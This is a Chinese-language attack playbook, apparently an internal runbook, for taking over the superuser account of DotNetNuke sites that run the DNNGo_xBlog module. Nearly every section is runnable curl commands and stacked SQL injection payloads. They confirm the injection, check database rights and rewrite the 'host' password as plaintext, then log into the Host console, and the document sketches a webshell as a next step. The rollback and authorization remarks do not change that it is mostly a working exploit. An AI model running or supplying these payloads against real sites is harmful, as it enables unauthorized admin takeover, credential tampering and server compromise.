# DNN + DNNGo_xBlog `Resource_Service.aspx` 堆叠注入 → 接管 Host 超级用户

适用于 DotNetNuke（DNN，实测 9.10.2）站点安装了第三方模块 **DNNGo_xBlog** 的场景。
该模块的前台 Ajax 端点把 POST 参数 `Categorys` 直接拼进 SQL，后端是 SQL Server
（`dbo.aspnet_Users` / `dbo.aspnet_Membership`），且连接账号为 **db_owner**。

DNN 的全局异常处理会把未捕获的 SQL 异常转成
`302 → /Default.aspx?tabid=<N>&error=An unexpected error has occurred`。
**这个 302 就是堆叠语句"确实执行了"的判据**（比盲注快得多，等于一个 error-based oracle）。

---

## 0. 前置条件

1. `GET /DesktopModules/DNNGo_xBlog/Resource_Service.aspx` 匿名可达（不需要登录）。
2. 知道某个装了该模块的 `TabId` 与 `ModuleId`：
   ```bash
   curl -sk "https://<TARGET>/Default.aspx?tabid=37" -o tab37.html
   grep -oiE 'DNNGo_xBlog[^"]{0,60}|mid=[0-9]+|ModuleId[^0-9]{0,8}[0-9]+' tab37.html | head
   ```
   找到形如 `Resource_Service.aspx?...ModuleId=444` 或 `<div id="dnn_ctr444_...">` 的模块号。
   拿不到 ModuleId 时，可对 1..2000 做一次低并发探测，判据见第 1 步的基线形态。
3. 目标 DB 连接账号具备 `db_owner`（实测 `IS_MEMBER('db_owner')=1`）。不确定就先跑第 3 步。
4. 全程走一个能出网的代理（如平台侧 `-x http://127.0.0.1:17890`），保持串行、≤2 req/s。

> 本页不需要 Cookie/登录态；`Token=AjaxArticles` 是模块约定的固定字面量。

---

## 1. 基线（必须先拿到正常列表）

```bash
HOST=https://<TARGET>
curl -sk -x http://127.0.0.1:17890 -o base.txt -w '%{http_code} %{size_download}\n' \
  -X POST "$HOST/DesktopModules/DNNGo_xBlog/Resource_Service.aspx" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'Token=AjaxArticles&PortalId=0&TabId=37&ModuleId=444&PageSize=10&PageIndex=1&Categorys=5'
```

- 命中形态：`200` + 约 28KB 的文章列表 HTML/JSON 片段。
- `404` / 500 / 空体 ⇒ 模块没装、ModuleId 不对，或路径大小写不符，**不要继续**。

固定 body 前缀（后续每个 payload 都沿用，只替换 `Categorys` 的值）：

```
Token=AjaxArticles&PortalId=0&TabId=37&ModuleId=444&PageSize=10&PageIndex=1&Categorys=<PAYLOAD>
```

---

## 2. 确认堆叠（error oracle）

```bash
enc() { python3 -c 'import sys,urllib.parse;print(urllib.parse.quote(sys.argv[1],safe=""))' "$1"; }
P=$(enc '5) ORDER BY 1;SELECT 1/0--/*n*/')
curl -sk -x http://127.0.0.1:17890 -D - -o /dev/null -w '\n%{http_code} %{size_download}\n' \
  -X POST "$HOST/DesktopModules/DNNGo_xBlog/Resource_Service.aspx" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "Token=AjaxArticles&PortalId=0&TabId=37&ModuleId=444&PageSize=10&PageIndex=1&Categorys=$P"
```

判据：

| 回显 | 含义 |
|---|---|
| `302` + `Location: /Default.aspx?tabid=..&error=..`，body ≈ 220–240B | **堆叠成立**（第二语句被执行并抛错） |
| `200` + 正常列表 | 引号/括号闭合不对，或该参数不在拼接位 |
| `500` | 应用层未捕获，同样说明语句执行了，改用第 3 步的 `SELECT CASE` 断言即可 |

尾巴 `/*n*/` 用来吃掉原 SQL 后面残留的括号/关键字（若原句是 `IN (...)` 形式也成立）。
闭合符按目标 SQL 形态试：`5)`、`5`、`5')`、`5))`（最多 4 种，别乱扫）。

时间盲版（error 页被 WAF 吞掉时）：
```
Categorys=5) ORDER BY 1;IF (1=1) WAITFOR DELAY '0:0:5'--/*n*/
```

---

## 3. 确认权限（db_owner）与读能力

```
Categorys=5) ORDER BY 1;SELECT CASE WHEN IS_MEMBER('db_owner')=1 THEN 1 ELSE 1/0 END--/*n*/
```
→ `200` = 是 db_owner；`302` = 不是（此时 INSERT/UPDATE/CREATE 大概率也不行，转只读枚举）。

探表（任何一步 302 就是否定）：
```
Categorys=5) ORDER BY 1;SELECT CASE WHEN (SELECT COUNT(*) FROM dbo.aspnet_Users WHERE Username='host')=1 THEN 1 ELSE 1/0 END--/*n*/
```
`aspnet_Users.Username` 里 DNN 的超级用户固定叫 `host`（`ApplicationId` 通常不用过滤，同一 portal 只有一个 host）。

---

## 4. 备份目标行（改之前必做）

```bash
EPOCH=$(date +%s)
P=$(enc "5) ORDER BY 1;SELECT * INTO zzBakM_$EPOCH FROM dbo.aspnet_Membership WHERE UserId=(SELECT UserId FROM dbo.aspnet_Users WHERE Username='host')--/*n*/")
# POST 同上，期望 200
# 断言备份成功
Q=$(enc "5) ORDER BY 1;SELECT CASE WHEN (SELECT COUNT(*) FROM zzBakM_$EPOCH)=1 THEN 1 ELSE 1/0 END--/*n*/")
# POST 同上，200 = 备份行已落地
```
表名 `zzBakM_<epoch>` 带时间戳，避免与历史残留冲突；若已存在同名表，`SELECT INTO` 会报错（302），换个后缀重试。

---

## 5. 改写 host 口令为明文并解锁

DNN 默认 `AspNetSqlMembershipProvider` 认 `PasswordFormat`：
`0=Clear`、`1=Hashed`、`2=Encrypted`。把该行改成 Clear + 明文口令即可直接用原文登录。

```bash
NEWPASS='<NEW_PASSWORD>'      # 高复杂度、仅本次使用；入库/记录时脱敏成 <REDACTED>
P=$(enc "5) ORDER BY 1;UPDATE dbo.aspnet_Membership SET Password='$NEWPASS',PasswordFormat=0,PasswordSalt='',IsLockedOut=0,FailedPasswordAttemptCount=0,LastPasswordChangedDate=GETDATE() WHERE UserId=(SELECT UserId FROM dbo.aspnet_Users WHERE Username='host');SELECT CASE WHEN @@ROWCOUNT=1 AND EXISTS(SELECT 1 FROM dbo.aspnet_Membership WHERE UserId=(SELECT UserId FROM dbo.aspnet_Users WHERE Username='host') AND PasswordFormat=0 AND Password='$NEWPASS') THEN 1 ELSE 1/0 END--/*n*/")
# POST 同上 → 200 = 写入并回读命中；302 = 没写进去
```

独立复核（每条单独发，比复合断言更好定位）：

| 断言 | 期望 |
|---|---|
| `...;SELECT CASE WHEN (SELECT PasswordFormat FROM dbo.aspnet_Membership WHERE UserId=(SELECT UserId FROM dbo.aspnet_Users WHERE Username='host'))=0 THEN 1 ELSE 1/0 END--` | 200 |
| `...;SELECT CASE WHEN (SELECT Password FROM dbo.aspnet_Membership WHERE ...)=NEWPASS THEN 1 ELSE 1/0 END--` | 200 |
| 对照：`PasswordFormat=1` 的判断 | 302（证明 oracle 不是恒真） |

> 常见坑：只改 `Password` 不改 `PasswordFormat` ⇒ 登录仍按哈希比对失败；
> 忘记 `IsLockedOut=0` / `FailedPasswordAttemptCount=0` ⇒ 账号被锁，登录返回同一页 200。

---

## 6. 登录 Host（超级用户）

DNN 的 Host 登录入口在门户 0：`/Host/ctl/Login/portalid/0`。

```bash
CJ=/tmp/cj.txt; rm -f $CJ
# 6.1 取表单隐藏域（每次 POST 前重抓，VIEWSTATE 会轮换）
curl -sk -x http://127.0.0.1:17890 -c $CJ "$HOST/Host/ctl/Login/portalid/0" -o login_get.html
grep -oE '__VIEWSTATE[^>]*value="[^"]*"|__EVENTVALIDATION[^>]*value="[^"]*"|__RequestVerificationToken[^>]*value="[^"]*"' login_get.html
# 6.2 提交
curl -sk -x http://127.0.0.1:17890 -b $CJ -c $CJ -D login_post.hdr -o /dev/null -w '%{http_code}\n' \
  -X POST "$HOST/Host/ctl/Login/portalid/0" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode '__EVENTTARGET=dnn$ctr$Login$Login_DNN$cmdLogin' \
  --data-urlencode '__VIEWSTATE=<粘上一步的值>' \
  --data-urlencode '__EVENTVALIDATION=<粘上一步的值>' \
  --data-urlencode '__RequestVerificationToken=<粘上一步的值>' \
  --data-urlencode 'dnn$ctr$Login$Login_DNN$txtUsername=host' \
  --data-urlencode 'dnn$ctr$Login$Login_DNN$txtPassword=<REDACTED>' \
  --data-urlencode 'dnn$ctr$Login$Login_DNN$chkCookie=on'
# 6.3 验证会话
curl -sk -x http://127.0.0.1:17890 -b $CJ -o host_page.html -w '%{http_code} %{size_download}\n' "$HOST/Host/portalid/0"
grep -o '<title>[^<]*</title>' host_page.html
```

判据（三者同时成立才算接管）：

1. POST 返回 `302`，`Location: https://<TARGET>/Host/portalid/0`；
2. 响应头 `Set-Cookie: authentication=DNN` 与 `.DOTNETNUKE=<32 位 hex>`；
3. 带 cookie `GET /Host/portalid/0` → `200`、约 115–120KB、`<title>` 含 `> Host`（Host 管理台）。

---

## 7. 拿到 Host 之后（后续方向，本条未落地）

Host 设置里可改文件扩展名白名单（Host Settings → 允许的扩展名）并指定可上传目录，
理论上能放开 `.aspx` 后落 webshell 拿服务器权限。**本条只验证到 Host 会话**，
webshell 部分需另行验证后再入库，不要在本条里当作已验证结论。

---

## 8. 失败原因速查

| 现象 | 常见原因 / 处置 |
|---|---|
| 基线就 404/500 | 模块未安装；`ModuleId`/`TabId` 不是该模块实例；路径大小写（`DNNGo_xBlog` 逐字节一致） |
| 所有 payload 都返回 200 正常列表 | `Categorys` 未参与拼接（不同小版本字段名不同），改试 `PageIndex`、`PageSize`、`OrderBy`、`SortDirection`；或闭合符不对（`5`/`5)`/`5')`） |
| 所有 payload 都 302 | 未必是"注入成功"——把这页当基线太粗糙，先用第 3 步 `CASE` 断言区分恒真/恒假；也可能是 WAF 统一改写成错误页（查响应头/WAF 指纹） |
| `CREATE TABLE`/`SELECT INTO` 302 | 不是 db_owner，或表已存在。改只读路径（`WAITFOR` + 条件计数） |
| UPDATE 断言 302 但口令似乎没变 | `username` 不是 `host`（查 `aspnet_Users` 里 `IsAnonymous=0` 的行）；`ApplicationId` 需额外过滤；表前缀不是 `dbo` |
| 登录返回 200 且停在登录页 | 口令未真正生效（`PasswordFormat` 未改/被重置）、`IsLockedOut=1`、或站点自定义 MembershipProvider 用了别的盐/算法（此时先看 `aspnet_Membership` 原行的 `PasswordFormat` 判断类型） |
| 登录 302 但 `/Host/...` 立刻跳回登录 | 站点对 Host 启用了 IP 白名单 / 2FA；改密到位也进不去，改为读 `aspnet_UsersInRoles`/配置表找其他管理面 |
| 全站都 302 到 error 页 | DNN 的 `customErrors` 全局开了，所有 SQL 异常同一页；此时只能靠 `CASE ... ELSE 1/0` 的真/假分化当盲 oracle |

## 9. 清理 / 回滚

```sql
-- 恢复被改的 host 行
UPDATE m SET Password=b.Password, PasswordFormat=b.PasswordFormat, PasswordSalt=b.PasswordSalt,
             IsLockedOut=b.IsLockedOut, FailedPasswordAttemptCount=b.FailedPasswordAttemptCount,
             LastPasswordChangedDate=b.LastPasswordChangedDate
FROM dbo.aspnet_Membership m JOIN zzBakM_<epoch> b ON m.UserId=b.UserId;

DROP TABLE zzBakM_<epoch>;
```
改口令属于破坏性动作，务必先备份（第 4 步）并在授权范围内立即回滚。